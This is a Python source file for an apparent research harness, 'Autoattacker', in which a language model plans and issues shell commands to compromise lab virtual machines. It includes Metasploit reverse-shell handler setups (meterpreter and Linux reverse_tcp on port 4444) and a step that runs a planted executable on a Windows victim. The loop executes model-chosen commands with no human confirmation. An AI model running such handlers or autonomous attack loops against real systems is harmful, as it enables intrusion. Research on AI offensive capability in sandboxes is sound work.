import os
import sys
import re
import urllib
from pathlib import Path
# from urllib.request import urlopen
from dotenv import load_dotenv
from termcolor import colored
import openai
sys.path.append("../langchain")
sys.path.append("../thinkgpt")
from thinkgpt.llm import ThinkGPT
import tiktoken
# from bs4 import BeautifulSoup
from spinner import Spinner
from exceptions import InvalidLLMResponseError
import json
import time
import winrm
from openai.embeddings_utils import get_embedding, cosine_similarity
import pandas as pd
import pickle
from prompt_template_happe import *
from utils import *

BASE_DIR = os.path.dirname(os.path.abspath(__file__))

class Autoattacker:
    def __init__(self, agent_model: str, summarizer_model: str, objective: str, max_context_size: int, max_memory_item_size: int, debug: bool = False, parser: bool = False, experience: bool = False, temp=0.0, exp_db=None, ORDER_FILE_PATH=None):
        print("autoattacker: ", agent_model)
        if MODEL == "QWEN":
            from thinkgpt.llm_qwen import ThinkGPT_Qwen as LLMClass
            self.agent = LLMClass(model_name=agent_model, openrouter_api_key=openrouter_api_key, temp=temp)
            self.summarizer = LLMClass(model_name=summarizer_model, openrouter_api_key=openrouter_api_key, temp=0.0)
            self.observation_parser = LLMClass(model_name=agent_model, openrouter_api_key=openrouter_api_key, temp=0.0)

        elif MODEL == "CLAUDE":
            from thinkgpt.llm_claude import ThinkGPT_Claude as LLMClass
            self.agent = LLMClass(
                model_name=agent_model,
                aws_access_key_id=aws_access_key_id,
                aws_secret_access_key=aws_secret_access_key,
                region_name=aws_region_name,
                temp=temp
            )
            self.summarizer = LLMClass(
                model_name=summarizer_model,
                aws_access_key_id=aws_access_key_id,
                aws_secret_access_key=aws_secret_access_key,
                region_name=aws_region_name,
                temp=0.0
            )
            self.observation_parser = LLMClass(
                model_name=agent_model,
                aws_access_key_id=aws_access_key_id,
                aws_secret_access_key=aws_secret_access_key,
                region_name=aws_region_name,
                temp=0.0
            )

        else:
            self.agent = ThinkGPT(model_name=agent_model, request_timeout=600, verbose=False, temp=temp)
            self.summarizer = ThinkGPT(model_name=summarizer_model, request_timeout=600, verbose=False, temp=0.0)
            self.observation_parser = ThinkGPT(model_name=agent_model, request_timeout=600, verbose=False, temp=0.0)

        self.exp_db = exp_db
        self.objective = objective
        self.max_context_size = max_context_size
        self.max_memory_item_size = max_memory_item_size
        self.debug = debug
        self.parser = parser
        self.experience = experience
        self.ORDER_FILE_PATH = ORDER_FILE_PATH
        self.threshold = 0.7

        self.summarized_history = ""
        self.criticism = ""
        self.thought = ""
        self.proposed_command_type = ""
        self.proposed_command = ""
        self.raw = ''
        self.account = ""
        self.shell = ""
        self.ip_addr = ""
        self.next_step = ""

        self.COST = False
        self.input_cost_file = os.path.join(BASE_DIR, "input_cost.txt")
        self.output_cost_file = os.path.join(BASE_DIR, "output_cost.txt")
        # if self.agent.model_name.startswith("gpt-35"):
        #     self.encoding = tiktoken.encoding_for_model("gpt-3.5-turbo")
        # else:
        #     self.encoding = tiktoken.encoding_for_model(self.agent.model_name)

        # Autoattacker.__init__ - Initialize token encoding
        try:
            self.encoding = tiktoken.encoding_for_model(self.agent.model_name)
        except KeyError:
            # For Claude/Anthropic models and other non-OpenAI models, use cl100k_base
            if "claude" in self.agent.model_name.lower() or "anthropic" in self.agent.model_name.lower():
                # Claude models use similar tokenization to GPT-4, cl100k_base is a good approximation
                self.encoding = tiktoken.get_encoding("cl100k_base")
            else:
                print(f"[WARN] Unknown model for tiktoken: {self.agent.model_name}, using cl100k_base encoding.")
                self.encoding = tiktoken.get_encoding("cl100k_base")


    def __update_memory(self, action: str, observation: str, update_summary: bool = True):
        if self.parser == True:
            data = {
                "name": "John",
                "age": 30,
                "city": "New York"
            }

            json_string = json.dumps(data)
            observation = self.observation_parser.predict(
                prompt=OBSERVATION_PROMPT.format(observation=observation) #, #json_string=json_string)
            )
            print("observation: ", observation)
            self.obs = observation
        if len(self.encoding.encode(observation)) > self.max_memory_item_size:
            observation = self.summarizer.chunked_summarize(
                observation, self.max_memory_item_size,
                instruction_hint=OBSERVATION_SUMMARY_HINT
                )
            if self.COST == True:
                with open(self.input_cost_file, 'a+', encoding="utf-8") as f: f.write(observation+OBSERVATION_SUMMARY_HINT+'\n')
                with open(self.output_cost_file, 'a+', encoding="utf-8") as f: f.write(observation+'\n')

        # if "memorize_thoughts" in action:
        #     new_memory = f"ACTION:\nmemorize_thoughts\nTHOUGHTS:\n{observation}\n"
        # else:
        new_memory = f"ACTION:\n{action}\nRESULT:\n{observation}\n"

        if update_summary:
            self.summarized_history = self.summarizer.summarize(
                f"Current summary:\n{self.summarized_history}\nAdd to summary:\n{new_memory}",
                self.max_memory_item_size,
                instruction_hint=HISTORY_SUMMARY_HINT
                )
            if self.COST == True:
                with open(self.input_cost_file, 'a+', encoding="utf-8") as f: f.write(f"Current summary:\n{self.summarized_history}\nAdd to summary:\n{new_memory}"+HISTORY_SUMMARY_HINT+'\n')
                with open(self.output_cost_file, 'a+', encoding="utf-8") as f: f.write(self.summarized_history+'\n')

        # print("new_memory", new_memory)
        # print("self.summarized_history", self.summarized_history)
        self.agent.memorize(new_memory)

    def __get_context(self) -> str:
        summary_len = len(self.encoding.encode(self.summarized_history))
        action_buffer = "\n".join(
            self.agent.remember( # concepts can be feed to search related memories
                limit=32, # how many latest memories to include
                sort_by_order=True,
                max_tokens=self.max_context_size - summary_len))
        context = f"SUMMARY\n{self.summarized_history}\nPREV ACTIONS:\n{action_buffer}"
        self.next_step = self.agent.predict(prompt=NEXT_STEP.format(objective=self.objective, context=context))
        if self.COST == True:
            with open(self.input_cost_file, 'a+', encoding="utf-8") as f: f.write(NEXT_STEP.format(objective=self.objective, context=context)+'\n')
            with open(self.output_cost_file, 'a+', encoding="utf-8") as f: f.write(context+'\n')

        return context

    def think(self, select_k=3):
        context = self.__get_context() # find the latest memories

        if self.debug:
            print("=======think context=========")
            print(context)
            print("=======think context=========")


        # add selection
        if (self.experience == True): # & (self.thought != ""):
            print("self.next_step", self.next_step)
            self.exp = self.search_docs(self.next_step, top_n=select_k)
            # print(self.exp)
            response_text = self.agent.predict(prompt = PROMPT.format(context=context, objective=self.objective, experience=self.exp))
            if self.COST == True:
                with open(self.input_cost_file, 'a+', encoding="utf-8") as f: f.write(PROMPT.format(context=context, objective=self.objective, experience=self.exp)+'\n')
                with open(self.output_cost_file, 'a+', encoding="utf-8") as f: f.write(response_text+'\n')

            self.exp.append(response_text)
            print("self.exp: ", self.exp)
            # select
            response_index = self.agent.select_chain.predict(question="Which command is the best one for the next step based on the instruction hint and the task objective? ONLY RETURN ONE INDEX OF THE CHOICE! Ranging FORM 0 to 3.", options=self.exp, instruction_hint=self.objective+'\n'+context, num_choices=1)
            if self.COST == True:
                with open(self.input_cost_file, 'a+', encoding="utf-8") as f: f.write("Which command is the best one for the next step based on the instruction hint and the task objective? ONLY RETURN ONE INDEX OF THE CHOICE! Ranging FORM 0 to 3."+str(self.exp)+self.objective+'\n')
                with open(self.output_cost_file, 'a+', encoding="utf-8") as f: f.write(str(response_index)+'\n')

            print("response_index: ", response_index)
            if response_index.isdigit():
                temp_index = max(0, min(int(response_index), select_k))
                response = self.exp[temp_index]
            else:
                for s in self.exp:
                    if re.search(response_index, s):
                        response = s
                        break
                    response = '<c>'+response_index+'<c>'
            # if response == response_text:
            #     print("\n**************choose the predicted one.\n")
            # exit()

        else:
            with open(os.path.join(BASE_DIR, 'prompt.txt'), 'a+', encoding="utf-8") as f:
                # print("==================prompt===============")
                f.write("==================prompt===============\n")
                f.write(PROMPT.format(context=context, objective=self.objective)+'\n')
            response = self.agent.predict(prompt=PROMPT.format(context=context, objective=self.objective))
            if self.COST == True:
                with open(self.input_cost_file, 'a+', encoding="utf-8") as f: f.write(PROMPT.format(context=context, objective=self.objective)+'\n')
                with open(self.output_cost_file, 'a+', encoding="utf-8") as f: f.write(response+'\n')

        if self.debug:
            print("========RAW RESPONSE======")
            print(response)
            print("========RAW RESPONSE======")

        self.raw = response
        PATTERN = r'^<r>(.*?)</r><t>(.*?)</t><c>(.*?)</c>'

        try:
            match = re.search(PATTERN, response, flags=re.DOTALL | re.MULTILINE)
            _thought = match[1]
            _command_type = match[2]
            _command = match[3]
            if not _command_type in ['execute_shell', 'done']:
                raise InvalidLLMResponseError from exc
        except Exception as exc:
            raise InvalidLLMResponseError from exc

        # Remove unwanted code formatting backticks
        _command = _command.replace("```", "")

        self.thought = _thought
        self.proposed_command_type = _command_type
        self.proposed_command = _command

    def search_docs(self, user_query, top_n=3):
        exp_db = self.exp_db
        embedding = get_embedding(
            user_query,
            engine="text-embedding-ada-002"
        )
        exp_db["similarities"] = exp_db.ada_v2.apply(lambda x: cosine_similarity(x, embedding))

        res = exp_db.sort_values("similarities", ascending=False).head(top_n)
        if self.debug:
            print(res[['c_data', 'similarities']])

        # res = res[res['similarities'] > self.threshold]

        result= []

        for index, row in res.iterrows():
            result.append("<r>{}</r><t>execute_shell</t><c>\n{}\n\n</c>".format(row["r_data"], row['c_data']))
        return result

    def defense_report(self):
        context = self.__get_context()

        response_text = self.agent.predict(
            prompt=DEFENSE_REPORT.format(context=context)
        )

        return response_text

    def exp_conclude(self):
        context = self.__get_context()
        print('\n==========exp context================\n')
        print(context)
        print('\n==========exp context================\n')

        response_text = self.agent.predict(prompt=EXP_HINT.format(context=context))

        return context, response_text

    def read_mind(self) -> tuple:
        _command = self.proposed_command
        # .replace("\n", "\\n") if len(self.proposed_command) < 64\
        #     else f"{self.proposed_command[:64]}...".replace("\n", "\\n")
        return (self.thought, self.proposed_command_type, _command)

    def get_status(self, LOG, file_path, log_file_path, MEMORY_UPDATE=True):
        while True:
            time.sleep(1)
            with open(file_path, 'rb') as f:
                try:  # catch OSError in case of a one line file
                    f.seek(-2, os.SEEK_END)
                    while f.read(1) != b'\n':
                        f.seek(-2, os.SEEK_CUR)
                except OSError:
                    f.seek(0)
                last_line = f.readline().decode()
            # print("last_line: ", last_line)
            data = json.loads(last_line)
            if (data['type'] == 'status'):
                self.obs = data['obs']
                print(data)
                self.__update_memory(f"{self.proposed_command_type}\n{self.proposed_command}", self.obs)
                if LOG == True:
                    with open(log_file_path, 'a+', encoding="utf-8") as f:
                        f.write('\n' + last_line)
                return True

    def env_reset(self, LOG, ORDER_FILE_PATH, log_file_path, Kali_VM_Name, Win10_VM_Name, WinServer, task_type='windows', ip=0):
        # reset kali and victim win10
        if task_type == 'windows':
            host = os.getenv("HYPERVISOR_HOST")
            username = os.getenv("HYPERVISOR_USERNAME")
            password = os.getenv("HYPERVISOR_PASSWORD")
            victim_cred_path = os.getenv("VICTIM_CRED_PATH")
            session = winrm.Session(host, auth=(username, password))
            # print(session)
            # # reset kali
            # result = session.run_ps("hostname")
            # check_ps(result)
            # ps_reset = f"""
            # $vmName = "Kali"
            # Stop-VM $vmName
            # $vmName | GET-VM | GET-VMSnapshot –Name "{Kali_VM_Name}" | RESTORE-VMSnapshot –confirm:$False
            # Start-VM $vmName
            # """
            # result = session.run_ps(ps_reset)
            # print("Kali Linux Reset: ")
            # check_ps(result)
            # start c2
            record = {
                "index": 0,
                "type": "reset",
                "thought": "reset the environment",
                "command_type": "execute_shell",
                "command": "msfconsole -x 'use multi/handler\n set payload windows/x64/meterpreter/reverse_tcp\n set LHOST 192.169.101.2\n set LPORT 4444\n run\n'\n",
                "raw": ""
            }
            self.proposed_command_type = "execute_shell"
            self.proposed_command = "use multi/handler\n set payload windows/x64/meterpreter/reverse_tcp\n set LHOST 192.169.101.2\n set LPORT 4444\n run\n"
            record = json.dumps(record)
            print("record, ", record)
            # record = ''.join(filter(str.isalnum, record))

            with open(ORDER_FILE_PATH, 'w', encoding="utf-8") as f:
                f.write(record)
            if LOG == True:
                with open(log_file_path, 'a+', encoding="utf-8") as f:
                    f.write(record)

            # reset victim
            ps_reset = f"""
            $vmName = "Victim_Win10"
            Stop-VM $vmName
            $vmName | GET-VM | GET-VMSnapshot –Name "{Win10_VM_Name}" | RESTORE-VMSnapshot –confirm:$False
            Start-VM $vmName
            """
            result = session.run_ps(ps_reset)

            print("Victim Win10 Reset: ")
            check_ps(result)
            # execute the malware
            time.sleep(10)
            self.get_status(LOG, ORDER_FILE_PATH, log_file_path)


            if WinServer == False:
                ps_win10 =f"""
                $cred = Import-Clixml "{victim_cred_path}"
                Invoke-Command -VMName Win10 -ScriptBlock {{ Start-Process -FilePath "C:\\Users\\victim\\Documents\\something.exe" -PassThru }} -credential $cred
                """
                result = session.run_ps(ps_win10)
                check_ps(result)
            else:
                ps_win10 =f"""
                $cred = Import-Clixml "{victim_cred_path}"
                Invoke-Command -VMName WinServer -ScriptBlock {{ Start-Process -FilePath "C:\\Users\\victim\\Documents\\something.exe" -PassThru }} -credential $cred
                """
                result = session.run_ps(ps_win10)
                check_ps(result)
            # self.get_status(LOG, ORDER_FILE_PATH, log_file_path)
        elif task_type == 'msf':
            record = {
                "index": 0,
                "type": "reset_msf",
                "thought": "reset the environment",
                "command_type": "execute_shell",
                "command": "msfconsole -q",
                "raw": ""
            }
            self.proposed_command_type = "execute_shell"
            self.proposed_command = "msfconsole -q"
            record = json.dumps(record)
            print("record, ", record)
            # record = ''.join(filter(str.isalnum, record))

            with open(ORDER_FILE_PATH, 'w', encoding="utf-8") as f:
                f.write(record)
            if LOG == True:
                with open(log_file_path, 'a+', encoding="utf-8") as f:
                    f.write(record)
        elif task_type == 'happe':
            record = {
                "index": 0,
                "type": "reset_happe",
                "thought": "reset the environment",
                "command_type": "execute_shell",
                "command": "ssh lowpriv@" + ip,
                "raw": "",
                "ip": ip
            }
            self.proposed_command_type = "execute_shell"
            self.proposed_command = "ssh lowpriv@" + ip
            record = json.dumps(record)
            print("record, ", record)
            # record = ''.join(filter(str.isalnum, record))

            with open(ORDER_FILE_PATH, 'w', encoding="utf-8") as f:
                f.write(record)
            if LOG == True:
                with open(log_file_path, 'a+', encoding="utf-8") as f:
                    f.write(record)
        elif task_type == 'linux':
            record = {
                "index": 0,
                "type": "reset_linux",
                "thought": "reset the environment",
                "command_type": "execute_shell",
                "command": "msfconsole -x 'use multi/handler\n set payload linux/x64/shell/reverse_tcp\n set LHOST 192.169.101.2\n set LPORT 4444\n run\n'\n",
                "raw": ""
            }
            self.proposed_command_type = "execute_shell"
            self.proposed_command = "use multi/handler\n set payload linux/x64/shell/reverse_tcp\n set LHOST 192.169.101.2\n set LPORT 4444\n run\n"
            record = json.dumps(record)
            print("record, ", record)
            with open(ORDER_FILE_PATH, 'w', encoding="utf-8") as f:
                f.write(record)
            if LOG == True:
                with open(log_file_path, 'a+', encoding="utf-8") as f:
                    f.write(record)
        return

    def assign_commands(self, ORDER_FILE_PATH, counter, thought, command_type, command):
        record = {
            "index": counter,
            "type": "order",
            "thought": thought,
            "command_type": command_type,
            "command": command,
            "raw": self.raw,
            "obs": self.obs
        }
        record = json.dumps(record)
        print("record", record)
        with open(ORDER_FILE_PATH, 'a+', encoding="utf-8") as f:
            f.write('\n' + record)
        return record

def main(MODEL, task_name):
    # Load environment variables
    LOG = get_bool_env("LOG")
    DEFENSE_REPORT = get_bool_env("DEFENSE_REPORT")
    ENV_RESET = get_bool_env("ENV_RESET")
    TASK_PATH = os.getenv("TASK_PATH")
    PROMPT_USER = get_bool_env("PROMPT_USER")
    ORDER_FILE_PATH = os.getenv("ORDER_FILE_PATH")
    EXP_DATA_PATH = os.getenv("EXP_DATA_PATH")
    WORK_DIR = os.getenv("WORK_DIR")

    # Load task data
    with open(TASK_PATH, 'r', encoding="utf-8") as f:
        task_data = json.load(f)
    task_info = task_data[task_name]
    print(task_info)
    task_info["model"] = MODEL
    MAX_STEP = task_info["failure_requirement"]["max_interaction"]
    OBJECTIVE = task_info["objective"]
    Kali_VM_Name = task_info["set_up"]["Kali"]
    Win10_VM_Name = task_info["set_up"]["Victim_Win10"]
    WinServer = task_info["set_up"]["WinServer"]
    temperature= task_info["set_up"]['temperature']
    EXPERIENCE = task_info["set_up"]['experience']
    DATABASE_PATH= task_info["set_up"]['database']
    task_type=task_info["set_up"]['task_type']
    IP = task_info["set_up"]['ip'] if task_info["set_up"]['ip'] else 0


    # if work_dir is None or not work_dir:
    #     # work_dir = os.path.join(Path.home(), "autoattacker")
    #     print("work_dir")
    if not os.path.exists(WORK_DIR):
        os.makedirs(WORK_DIR)
    print(f"Working directory is {WORK_DIR}")
    try:
        os.chdir(WORK_DIR)
    except FileNotFoundError:
        print("Directory doesn't exist. Set WORK_DIR to an existing directory or leave it blank.")
        sys.exit(0)

    # need to update if the databse is  too large
    with open(DATABASE_PATH, 'rb') as file:
        example_database = pickle.load(file)

    autoattacker = Autoattacker(
        os.getenv("MODEL"),
        os.getenv("SUMMARIZER_MODEL"),
        OBJECTIVE,
        int(os.getenv("MAX_CONTEXT_SIZE")),
        int(os.getenv("MAX_MEMORY_ITEM_SIZE")),
        get_bool_env("DEBUG"),
        get_bool_env("PARSER"),
        EXPERIENCE,
        temperature,
        example_database,
        ORDER_FILE_PATH
    )

    timestr = time.strftime("%Y%m%d-%H%M%S")
    task_info = json.dumps(task_info)

    if LOG == True:
        log_file_path = WORK_DIR + '\\log' + timestr+'_'+ task_name +'.txt'
        with open(log_file_path, 'w', encoding="utf-8") as f:
            f.write(task_info + '\n')
            f.write(PROMPT)
            f.write("\n")
    else:
        log_file_path = None

    autoattacker.log_file_path = log_file_path
    autoattacker.LOG = LOG

    if ENV_RESET:
        autoattacker.env_reset(LOG, ORDER_FILE_PATH, log_file_path, Kali_VM_Name, Win10_VM_Name, WinServer, task_type, IP)
    else:
        autoattacker.agent_reset(LOG, ORDER_FILE_PATH, log_file_path, Kali_VM_Name, Win10_VM_Name)
    command_type = None
    print("==== finish resetting environment =====")

    counter = 0
    while True:
        if counter > MAX_STEP:
            print(f'failed and reached the max step {MAX_STEP}.')
            return
        if autoattacker.get_status(LOG, ORDER_FILE_PATH, log_file_path):
            counter += 1
            time.sleep(1)
            try:
                print("thinking...")
                with Spinner():
                    autoattacker.think()
            except InvalidLLMResponseError:
                print(colored("Invalid LLM response, retrying...", "red"))
                continue
            (thought, command_type, command) = autoattacker.read_mind()
            print(colored(f"Autoattacker: {thought}\nCmd_type: {command_type}, Cmd: {command}", "cyan"))

            record = autoattacker.assign_commands(ORDER_FILE_PATH, counter, thought, command_type, command)
            # record = {
            #     "index": counter,
            #     "type": "order",
            #     "thought": thought,
            #     "command_type": command_type,
            #     "command": command,
            #     "raw": autoattacker.raw,
            #     "obs": autoattacker.obs
            #     # "exp": autoattacker.exp
            # }
            # record = json.dumps(record)
            # print("record", record)
            # with open(ORDER_FILE_PATH, 'a+') as f:
            #     f.write('\n' + record)
        if LOG == True:
            with open(log_file_path, 'a+', encoding="utf-8") as f:
                f.write('\n' + record)


        if command_type == "done":
            print("Task is completed.")
            # summarize the experience
            if DEFENSE_REPORT == True:
                response = autoattacker.defense_report()
                if LOG == True:
                    with open(log_file_path, 'a+', encoding="utf-8") as f:
                        f.write('\ndefense report\n' + response)
            # if (EXPERIENCE == True) &
            # if (LOG == True):
            #     context, response = autoattacker.exp_conclude()
            #     with open(log_file_path, 'a+') as f:
            #         f.write('\n===Experience Summary===\n' + context + '\n' + response)
            return

        # elif PROMPT_USER:
        #     user_input = input('Press enter to continue or abort this action by typing feedback: ')
    return


if __name__ == "__main__":
    # MODEL = 'GPT-4'
    # MODEL = 'QWEN'
    MODEL = 'CLAUDE'
    task_name = 'cron_calling_user_file_cron_visible' # add the task list name/add in the readme.md
    if MODEL == 'GPT-4':
        # GPT-4
        load_dotenv(".env_4")
        openai.api_key = os.getenv("OPENAI_API_KEY")
        # openai.api_type = "azure"
        # openai.api_base = "https://stg-ap-gptgrader.openai.azure.com/" # GPT-4
        # openai.api_version = "2023-07-01-preview"

        # openai.api_base = "https://api.openai.com/v1"
    elif MODEL == 'GPT-3.5':
        # GPT-3.5
        load_dotenv(".env_35_azure")
        openai.api_key = os.getenv("OPENAI_API_KEY")
        openai.api_type = "azure"
        openai.api_base = "https://stg-ap-gptgrader.openai.azure.com/"
        openai.api_version = "2023-07-01-preview"
    elif MODEL == "QWEN":
        load_dotenv(".env_qwen")
        openrouter_api_key = os.getenv("OPENROUTER_API_KEY")
    elif MODEL == "CLAUDE":
        # Claude via AWS Bedrock
        load_dotenv(".env_claude")
        aws_access_key_id = os.getenv("AWS_ACCESS_KEY_ID")
        aws_secret_access_key = os.getenv("AWS_SECRET_ACCESS_KEY")
        aws_region_name = os.getenv("AWS_REGION_NAME", "us-east-1")

        # Load OpenAI key for embeddings (experience feature) if not already set
        if not os.getenv("OPENAI_API_KEY"):
            load_dotenv(".env_4", override=False)  # Load GPT-4 env for OpenAI key
            openai.api_key = os.getenv("OPENAI_API_KEY")
    else:
        print("wrong model.")
        exit()
    # print(openai.api_key)
    main(MODEL, task_name)

